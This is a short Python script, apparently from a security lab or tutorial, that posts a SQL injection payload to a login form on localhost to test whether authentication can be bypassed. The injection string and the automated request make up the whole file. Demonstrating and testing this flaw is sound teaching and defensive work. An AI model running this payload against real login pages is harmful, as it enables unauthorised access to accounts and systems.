import requests

# This simulates an attacker sending requests directly to the server
url = "http://127.0.0.1:5000/login"

# Payload designed to exploit SQL Injection vulnerability
# The input "' OR '1'='1' -- " alters the DQL query logic:
# Result: authentication is bypassed without valid credentials
payload = {
    "username": "' OR '1'='1' -- ",
    "password": "anything" # Password does not matter since there is an injection
}

# Send POST request to the login endpoint with malicious input
# This simulates how an attacker would automate an injection attack
response = requests.post(url, data=payload)

# If vulnerable --> "Login Succesful"
# If secured --> "Login Failed"

print("Response from server:")
print(response.text)